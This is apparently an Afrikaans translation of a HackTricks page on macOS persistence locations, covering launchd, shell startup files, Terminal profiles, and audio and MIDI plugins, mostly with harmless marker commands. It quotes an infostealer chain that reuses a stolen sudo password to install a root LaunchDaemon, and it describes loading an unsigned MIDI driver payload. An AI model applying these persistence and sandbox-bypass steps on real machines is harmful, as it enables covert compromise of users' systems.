# <span class="translation-source-anchor" id="macos-auto-start"></span>macOS-outomatiese begin

{{#include ../banners/hacktricks-training.md}}

Hierdie afdeling is grootliks gebaseer op die blogreeks [**Beyond the good ol' LaunchAgents**](https://theevilbit.github.io/beyond/). Die doel daarvan is om plekke te identifiseer waar die skryf van ’n lêer later kode-uitvoering kan veroorsaak, die gebeurtenis wat uitvoering aktiveer, en die vereiste toestemmings. Die teenwoordigheid van ’n ligging is nie bewys dat die meganisme geaktiveer is nie. Die plaaslike kontroles hieronder is op macOS 26.5.2 (5 Oktober 2026) uitgevoer; dit bevestig nie gedrag in elke macOS-vrystelling nie.

> [!NOTE]
> “Skryf-geaktiveer” beteken nie altyd “loop onmiddellik nadat daar geskryf is” nie. Sommige liggings word slegs gelees wanneer ’n gebruiker aanmeld, wanneer ’n spesifieke toepassing begin, of wanneer ’n gebruiker ’n handeling uitvoer. ’n Skryfbare loonvrag binne ’n reeds gekonfigureerde taak is ook iets anders as toestemming om ’n nuwe taak te registreer. Toets dit in ’n weggooibare rekening of VM voordat jy op ’n tegniek staatmaak.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Omseiling van sandbox

> [!TIP]
> Hier kan jy beginliggings vind wat nuttig is vir **omseiling van sandbox** , waarmee jy eenvoudig iets kan uitvoer deur dit **na ’n lêer te skryf** en **te wag** op ’n baie **algemene** **handeling**, ’n bepaalde **tydperk** of ’n **handeling wat jy gewoonlik kan uitvoer** vanuit ’n sandbox sonder worteltoestemmings.

### Launchd

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Ligginge

- **`/Library/LaunchAgents`**
  - **Sneller**: Gebruiker meld aan (of uitdruklike registrasie)
  - Worteltoegang vereis
- **`/Library/LaunchDaemons`**
  - **Sneller**: Stelsel begin (of uitdruklike registrasie)
  - Worteltoegang vereis
- **`/System/Library/LaunchAgents`**
  - **Sneller**: Gebruiker meld aan; beskermde Apple-stelselligging
- **`/System/Library/LaunchDaemons`**
  - **Sneller**: Stelsel begin; beskermde Apple-stelselligging
- **`~/Library/LaunchAgents`**
  - **Sneller**: Gebruiker meld weer aan

Daar is geen `~/Library/LaunchDaemons`-ligging wat deur `launchd` geskandeer word nie. Take per gebruiker hoort in `~/Library/LaunchAgents`; die stelsel se daemon-gids is `/Library/LaunchDaemons`. [Apple se launchd-opstartgids](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) dokumenteer die liggings wat geskandeer word.

> [!TIP]
> As ’n interessante feit: **`launchd`** bevat ’n ingebedde eienskapslys in ’n Mach-o-afdeling, `__Text.__config`, wat ander bekende dienste bevat wat launchd moet begin. Boonop kan hierdie dienste `RequireSuccess`, `RequireRun` en `RebootOnSuccess` bevat, wat beteken dat hulle uitgevoer moet word en suksesvol moet voltooi.
>
> Natuurlik kan dit nie gewysig word nie weens kodeondertekening.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Beskrywing en uitbuiting

**`launchd`** is die **eerste** **proses** wat deur die OX S-kern tydens opstart uitgevoer word, en die laaste een wat tydens afskakeling eindig. Dit moet altyd **PID 1** hê. Hierdie proses sal die konfigurasies wat in die **ASEP** -**plist** -lêers aangedui word, **lees en uitvoer** in:

- `/Library/LaunchAgents`: Agente per gebruiker wat deur die administrateur geïnstalleer is
- `/Library/LaunchDaemons`: Daemons vir die hele stelsel wat deur die administrateur geïnstalleer is
- `/System/Library/LaunchAgents`: Agente per gebruiker wat deur Apple verskaf word.
- `/System/Library/LaunchDaemons`: Daemons vir die hele stelsel wat deur Apple verskaf word.

Wanneer ’n gebruiker aanmeld, laai `launchd` die plist-lêers in daardie gebruiker se `~/Library/LaunchAgents` met daardie gebruiker se toestemmings. Take word volgens hul sleutels begin; die blote laai van ’n plist beteken nie dat ’n proses onmiddellik uitgevoer word nie.

Die **hoofverskil tussen agente en daemons is dat agente gelaai word wanneer die gebruiker aanmeld, terwyl daemons tydens stelselopstart gelaai word** (omdat daar dienste soos ssh is wat uitgevoer moet word voordat enige gebruiker toegang tot die stelsel kry). Agente kan ook ’n GUI gebruik, terwyl daemons in die agtergrond moet loop.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Elke `ProgramArguments`-element is ’n afsonderlike argument; `launchd` ontleed nie ’n enkele string as ’n dopopdrag nie. Die reggestelde voorbeeld hierbo kan vir sintaksis nagegaan word sonder om dit te laai, met `plutil -lint /path/to/example.plist`. Sien die plaaslike `man launchd.plist`-inskrywing vir `ProgramArguments`, `RunAtLoad` en `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Lêergebeurtenis-snellers in bestaande take

’n **Reeds gelaaide** agent of daemon kan `WatchPaths` gebruik om te begin wanneer ’n benoemde pad verander. `QueueDirectories` begin ’n taak terwyl ’n gids nie leeg is nie; `StartOnMount` begin wanneer ’n volume gemonteer word. [Apple se launchd-gids](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) bevat voorbeelde van `WatchPaths` en `QueueDirectories`. ’n Skryfbewerking na ’n lêer wat dopgehou word, aktiveer die **reeds gekonfigureerde taak**; dit maak slegs arbitrêre kode-uitvoering moontlik as die skrywer ook beheer het oor die taak se uitvoerbare lêer, skrip of data wat die taak interpreteer. Die blote skryf van ’n nuwe plist buite ’n geskandeerde of geregistreerde ligging laai dit nie.

Hierdie selfopruimende PoC registreer ’n uniek benoemde **tydelike gebruikersagent**, verander slegs sy eie lêer waarop daar gemonitor word, en verwyder die agent. Dit is suksesvol op macOS 26.5.2 uitgevoer sonder om af te meld of te herbegin:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

Die plaaslike uitvoering het `watch fired: True` vertoon, en `bootout` het geslaag. `launchctl bootstrap` word hier slegs binne die geïsoleerde PoC gebruik; dit is **nie** nodig vir ’n taak wat reeds gelaai is nie. Om ’n bestaande taak veilig te beoordeel, lees sy plist en die opgeloste `ProgramArguments`-pad, en kyk dan of die betrokke uitvoerbare lêer of geïnterpreteerde lêer skryfbaar is, sonder om dit te verander.

Daar is gevalle waar ’n **agent uitgevoer moet word voordat die gebruiker aanmeld**; dit word **PreLoginAgents** genoem. Dit is byvoorbeeld nuttig om by aanmelding ondersteunende tegnologie te voorsien. Hulle kan ook gevind word in `/Library/LaunchAgents`(sien [**hier**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) ’n voorbeeld).

> [!TIP]
> Nuwe Daemons- of Agents-konfigurasielêers sal **ná die volgende herlaai of met** `launchctl load <target.plist>` gelaai word. Dit is **ook moontlik om .plist-lêers sonder daardie uitbreiding te laai** met `launchctl -F <file>` (daardie plist-lêers sal egter nie outomaties ná herlaai gelaai word nie).\
> Dit is ook moontlik om dit met `launchctl unload <target.plist>` te **ontlaai** (die proses waarna dit verwys, sal beëindig word),
>
> Om **te verseker** dat daar nie **enigiets** (soos ’n oorheersing) is wat ’n **Agent** of **Daemon** **verhinder** **om te** **loop** nie, voer uit: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Lys al die agente en daemons wat deur die huidige gebruiker gelaai is:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Voorbeeld van ’n kwaadwillige LaunchDaemon-ketting (hergebruik van wagwoord)

’n Onlangse macOS-inligtingsteler het ’n **vasgelegde sudo-wagwoord** hergebruik om ’n gebruikersagent en ’n wortel-LaunchDaemon te installeer:<sup>[[1]](#references)</sup>

- Skryf die agentlus na `~/.agent` en maak dit uitvoerbaar.
- Genereer ’n plist in `/tmp/starter` wat na daardie agent verwys.
- Hergebruik die gesteelde wagwoord met `sudo -S` om dit na `/Library/LaunchDaemons/com.finder.helper.plist` te kopieer, stel `root:wheel` in en laai dit met `launchctl load`.
- Begin die agent stilweg via `nohup ~/.agent >/dev/null 2>&1 &` om die uitvoer los te koppel.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> ’n Daemon-plist wat in `/Library/LaunchDaemons` geplaas word, word nie veilig bloot omdat dit aan ’n gebruiker behoort nie. `launchd` vereis toepaslike eienaarskap en toestemmings vir stelseltake en kan ’n onveilige plist verwerp. ’n Daemon wat deur root besit word, loop gewoonlik as root, tensy sy konfigurasie ’n ander rekening kies. Gaan die taak se `UserName`, `GroupName`, eienaarskap en `launchctl`-diagnostiek na; moenie die uitvoeringsidentiteit bloot uit die naam van die plist-eienaar aflei nie.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Meer inligting oor launchd

**`launchd`** is die **eerste** gebruikersmodusproses wat vanaf die **kern** begin word. Die proses moet **suksesvol** begin en **mag nie eindig of ineenstort nie**. Dit is selfs **beskerm** teen sommige **doodmaakseine**.

Een van die eerste dinge wat `launchd` sou doen, is om al die **daemons** te **begin** , soos:

- **Tydhouer-daemons** wat volgens ’n tydskedule uitgevoer word:
  - `com.apple.atrun.plist` roep `/usr/libexec/atrun` op met `StartInterval = 30` sekondes in macOS 26.5.2; die effektiewe geaktiveerde toestand daarvan kan verskil van die plist se `Disabled`-sleutel, omdat launchd oorheersings afsonderlik bewaar.
  - `com.vix.cron.plist` roep `/usr/sbin/cron` op wanneer `/usr/lib/cron/tabs` take bevat. `com.apple.systemstats.daily` is ’n ander geskeduleerde diens, nie die cron-daemon nie.
- **Netwerkdaemone** soos:
  - `org.cups.cups-lpd`: Luister op TCP (`SockType: stream`) met `SockServiceName: printer`
    - SockServiceName moet óf ’n poort óf ’n diens uit `/etc/services` wees
  - `com.apple.xscertd.plist`: Luister op TCP-poort 1640
- **Pad-daemone** wat uitgevoer word wanneer ’n gespesifiseerde pad verander:
  - `com.apple.postfix.master`: Kontroleer die pad `/etc/postfix/aliases`
- **IOKit-kennisgewingsdaemone**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Mach-poort:**
  - `com.apple.xscertd-helper.plist`: Dit dui in die `MachServices`-inskrywing die naam `com.apple.xscertd.helper` aan
- **Gebeurtenisagent vir gebruikers:**
  - Dit verskil van die vorige een. Dit laat launchd programme in reaksie op ’n spesifieke gebeurtenis begin. In hierdie geval is die hoofbinêre lêer egter nie `launchd` nie, maar `/usr/libexec/UserEventAgent`. Dit laai inproppe uit die SIP-beperkte vouer /System/Library/UserEventPlugins/, waar elke inprop sy initialiseringsfunksie aandui in die `XPCEventModuleInitializer`-sleutel of, in die geval van ouer inproppe, in die `CFPluginFactories`-woordeboek onder die sleutel `FB86416D-6164-2070-726F-70735C216EC0` van sy `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>dop-opstartlêers

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Beskrywing (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Maar jy moet ’n toepassing vind met ’n TCC-omseiling wat ’n dop uitvoer wat hierdie lêers laai

#### <span class="translation-source-anchor" id="locations-1"></span>Liggings

- **`~/.zshenv`** (of ’n nuwer saamgestelde weergawe **`~/.zshenv.zwc`**)
  - **Sneller**: Enige gewone zsh-aanroep, insluitend ’n nie-interaktiewe `zsh -c`; `zsh -f` slaan gebruikers se opstartlêers oor.
- **`~/.zshrc`**
  - **Sneller**: Interaktiewe zsh begin.
- **`~/.zprofile`, `~/.zlogin`**
  - **Sneller**: ’n Login-zsh begin; hierdie lêers word onderskeidelik voor en ná `.zshrc` gelees.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Sneller**: Maak ’n terminaal met zsh oop
  - Worteltoegang vereis
- **`~/.zlogout`**
  - **Sneller**: ’n Login-zsh sluit normaal af; nie elke terminaal- of dopafsluiting nie.
- **`/etc/zlogout`**
  - **Sneller**: Sluit ’n terminaal met zsh af
  - Worteltoegang vereis
- Moontlik meer in: **`man zsh`**
- **`~/.bashrc`**
  - **Sneller**: Begin ’n interaktiewe **nie-login** Bash. ’n Interaktiewe login-Bash lees dit slegs as ’n login-lêer dit uitdruklik bron.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Sneller**: Begin login-Bash; die eerste leesbare lêer in daardie volgorde word uitgevoer. `~/.profile` word oorgeslaan as enige van die twee vroeëre lêers bestaan.
- **`/etc/profile`**
  - **Sneller**: Begin login-Bash; om dit te verander, vereis worteltoegang.
- **`~/.tcshrc`** of, as dit ontbreek, **`~/.cshrc`**
  - **Sneller**: Begin `tcsh`, insluitend ’n nie-interaktiewe `tcsh -c` op hierdie Mac. Die gebruiker moet werklik `tcsh` aanroep; dit is nie die verstek-macOS-dop nie.
- **`~/.login`**
  - **Sneller**: Begin ’n login-`tcsh` nadat sy rc-lêer uitgevoer is.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Sneller**: Dit behoort met xterm te aktiveer, maar dit **is nie geïnstalleer nie** , en selfs ná installering word hierdie fout gegee: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Beskrywing en ontginning

Wanneer ’n dopomgewing soos `zsh` of `bash` begin word, word **sekere opstartlêers uitgevoer**. macOS gebruik tans `/bin/zsh` as die verstek-dop. Of Terminal of SSH ’n login- of interaktiewe dop begin, hang van hul konfigurasie af; moenie aanneem dat elke lêer hierbo in elke sessie uitgevoer word nie. Hoewel `bash` en `sh` ook in macOS beskikbaar is, moet hulle uitdruklik aangeroep word om dit te gebruik.<sup>[[2]](#references)</sup> Die [zsh-verwysing vir opstartlêers](https://zsh.sourceforge.io/Doc/Release/Files.html) spesifiseer die volgorde, die `ZDOTDIR`-oorruling en die `.zwc`-reël.

Die volgende leesalleen-eksperiment het ’n weggooibare `ZDOTDIR` op macOS 26.5.2 gebruik. Dit wys watter gebruikerslêers gelees is; geen werklike dopopstartlêer is verander nie:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

Die waargenome volgorde was `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` moet reeds na die alternatiewe gids wys; om bloot lêers in ’n willekeurige gids te skryf, is nie genoeg nie.

[Bash se opstartverwysing](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) onderskei tussen login- en interaktiewe doppe. Op die macOS 26.5.2-toetsmasjien het ’n geïsoleerde `HOME` wat al vier gebruikersopstartlêers bevat, die volgende opgelewer: `bash -c` → geen, `bash -ic` → `.bashrc`, `bash -lc` en `bash -lic` → slegs `.bash_profile`. Deur `.bash_profile` te verwyder, het login-Bash `.bash_login` gelees, en daarna `.profile` toe dit ook verwyder is. `BASH_ENV` kan nie-interaktiewe Bash na ’n lêer laat wys, maar daardie omgewingsveranderlike moet reeds in die aanroepende proses gestel wees. ’n Uitdruklike `exit` uit ’n login-Bash kan ook `~/.bash_logout` laai.

Die plaaslike `tcsh(1)`-handleiding beskryf die afsonderlike opstartvolgorde. Met ’n weggooibare `HOME` het `/bin/tcsh -c :` `.tcshrc` gelees, of `.cshrc` wanneer `.tcshrc` nie teenwoordig was nie. ’n Weggooibare aanmeld-`tcsh` het `.tcshrc` en `.login` gelees. Hierdie kontroles het slegs tydelike lêers geskep en verwyder.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Hergeopende toepassings

> [!CAUTION]
> Die opstel van die aangeduide uitbuiting en die uit- en weer aanmeld, of selfs herbegin, het nie tydens toetsing die toepassing uitgevoer nie. Die toepassing moet dalk loop wanneer hierdie handelinge uitgevoer word.

**Beskrywing**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Ligging

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Sneller**: Herbegin wat toepassings heropen

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Beskrywing en uitbuiting

Al die toepassings wat heropen moet word, is in die plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Om dus jou eie toepassing deur die heropeningsproses te laat begin, hoef jy net jou toepassing **by die lys te voeg**.

Die UUID kan gevind word deur daardie gids te lys, of met `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Om te kontroleer watter toepassings heropen sal word, kan jy die volgende doen:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Om **’n toepassing by hierdie lys te voeg** , kan jy die volgende gebruik:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Terminal-voorkeure

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Terminal gebruik die gebruiker se FDA-toestemmings wanneer dit gebruik word

#### <span class="translation-source-anchor" id="location-1"></span>Ligging

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Sneller**: Maak ’n nuwe Terminal-venster of -oortjie oop met die profiel waarvan die dopinstellings die opstartopdrag bevat

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Beskrywing en uitbuiting

In **`~/Library/Preferences`** word die voorkeure van die gebruiker se toepassings gestoor. Sommige van hierdie voorkeure kan ’n konfigurasie bevat om **ander toepassings/skrifte uit te voer**.<sup>[[5]](#references)</sup>

Die Terminal kan byvoorbeeld ’n opdrag tydens die opstart uitvoer:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Hierdie konfigurasie word soos volg in die lêer **`~/Library/Preferences/com.apple.Terminal.plist`** weerspieël:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

As die betrokke profiel ’n opstartopdrag bevat en Terminal daardie voorkeur lees, kan ’n nuwe sessie wat daardie profiel gebruik dit uitvoer. [Apple se huidige Terminal-gids](https://support.apple.com/guide/terminal/trmlshll/mac) dokumenteer die opdrag per profiel onder **Shell → Startup** . Dit is nie genoeg om Terminal bloot oop te maak sonder ’n nuwe sessie wat daardie profiel gebruik nie. Die voorkeurwysigings hieronder is **nie** op die navorsings-Mac uitgevoer nie.

Jy kan dit vanaf die opdragreël byvoeg met:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Terminal-skrifte / Ander lêeruitbreidings

- Nuttig om sandbox-beperkings te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Terminal gebruik die gebruiker se FDA-toestemmings wanneer die gebruiker dit gebruik

#### <span class="translation-source-anchor" id="location-2"></span>Ligging

- **Enige plek**
  - **Sneller**: Maak die spesifieke `.terminal`-, `.command`- of `.tool`-lêer oop

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Beskrywing en uitbuiting

As ’n gebruiker ’n **`.terminal`** -instellingslêer oopmaak, kan Terminal ’n sessie vanuit sy profiel skep; uitvoerbare **`.command`** - en **`.tool`** -lêers kan ook in Terminal oopgemaak word. Dit is ’n eksplisiete sneller om ’n lêer oop te maak, nie uitvoering deur bloot Terminal oop te maak nie. Enige geërfde TCC-toegang hang af van Terminal se werklike toestemmings en die handeling wat probeer word. Die historiese voorbeeld hieronder is nie op die navorsings-Mac uitgevoer nie.

Probeer dit met:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Jy kan ook die uitbreidings **`.command`**, **`.tool`** gebruik; dit bevat gewone dopskripte en sal ook deur Terminal oopgemaak word.

> [!CAUTION]
> As Terminal **Volledige skyftoegang** het, sal dit daardie handeling kan voltooi (let daarop dat die uitgevoerde opdrag in ’n Terminal-venster sigbaar sal wees).

### <span class="translation-source-anchor" id="audio-plugins"></span>Oudio-inproppe

Skrywe: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Beskrywing: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [🟠](https://emojipedia.org/large-orange-circle)
  - Jy kry dalk ekstra TCC-toegang

#### <span class="translation-source-anchor" id="location-3"></span>Ligging

- **`/Library/Audio/Plug-Ins/HAL`**
  - Worteltoegang vereis
  - **Sneller**: Die Core Audio-bediener laai ’n versoenbare HAL-toestelinprop; ’n bedienerherbegin kan herontdekking veroorsaak
- **`/Library/Audio/Plug-ins/Components`**
  - Worteltoegang vereis
  - **Sneller**: ’n Oudio-gasheer ontdek en instansieer die geïnstalleerde Audio Unit
- **`~/Library/Audio/Plug-ins/Components`**
  - **Sneller**: ’n Oudio-gasheer ontdek en instansieer die geïnstalleerde Audio Unit
- **`/System/Library/Components`**
  - Ligging wat deur Apple voorsien en deur die stelsel beskerm word
  - **Sneller**: ’n Oudio-gasheer instansieer ’n ooreenstemmende stelselkomponent

#### <span class="translation-source-anchor" id="description"></span>Beskrywing

Volgens die vorige beskrywings is dit moontlik om **sommige oudio-inproppe te bou** en hulle te laat laai.<sup>[[6]](#references)[[7]](#references)</sup>

HAL-toestelinproppe en Audio Units volg verskillende laaipaaie. [Apple se gids vir Audio Unit-gasheer](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) sê dat ’n gasheer ’n komponent moet vind en instansieer; om een na ’n skandeergids te kopieer of `coreaudiod` te herbegin, bewys nie op sigself dat dit uitgevoer word nie. AUv2-inproppe loop in die gasheerproses, terwyl [Apple se huidige riglyne vir Audio Unit](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) sê dat AUv3 by verstek op macOS in ’n aparte proses loop. Handtekening-, sandbox- en biblioteekvalideringskontroles hang van die gasheer af. Geen oudio-inprop is op die navorsings-Mac geïnstalleer of uitgevoer nie.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>CoreMIDI-drywers (MIDIServer)

Beskrywing: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Jou kode loop binne die `MIDIServer`-proses, nie binne jou app se sandbox nie
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` loop in sy eie `seatbelt`-sandboxprofiel

#### <span class="translation-source-anchor" id="location-4"></span>Ligging

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Geen worteltoegang nodig nie (skryfbaar deur gebruiker)
  - **Sneller**: `MIDIServer` begin (weer). Dit word op aanvraag geloods wanneer enige proses CoreMIDI vir die eerste keer gebruik (deur *Oudio-MIDI-opstelling*, GarageBand, ’n DAW of ’n bladsy wat WebMIDI gebruik, te open)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Worteltoegang nodig
  - **Sneller**: dieselfde as hierbo

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Beskrywing en uitbuiting

Apple se `MIDIServer` (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) laai MIDI-**drywer** -bundels uit die `Audio/MIDI Drivers`-gidse. Die binêre lêer is deur Apple onderteken, maar word met die `com.apple.security.cs.disable-library-validation`-toestemming gelewer, dus sal dit ’n bundel laai wat **ong onderteken is of ad hoc deur ’n ander span onderteken is**, wat kode-uitvoering binne ’n afsonderlike, Apple-besitte proses **sonder worteltoegang**.<sup>[[53]](#references)</sup>

Geverifieer op macOS 26 (leesalleen):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

’n Drywer is ’n standaardbundel wat ’n `MIDIDriverInterface`-fabriek uitvoer; as die loonvrag in die fabriek/konstruktor geplaas word, loop dit sodra `MIDIServer` die drywers opsom. Bou dit, plaas dit as `~/Library/Audio/MIDI Drivers/Evil.plugin` en aktiveer dan die laai daarvan sonder om af te meld of te herlaai:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>QuickLook-inproppe

Uiteensetting: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

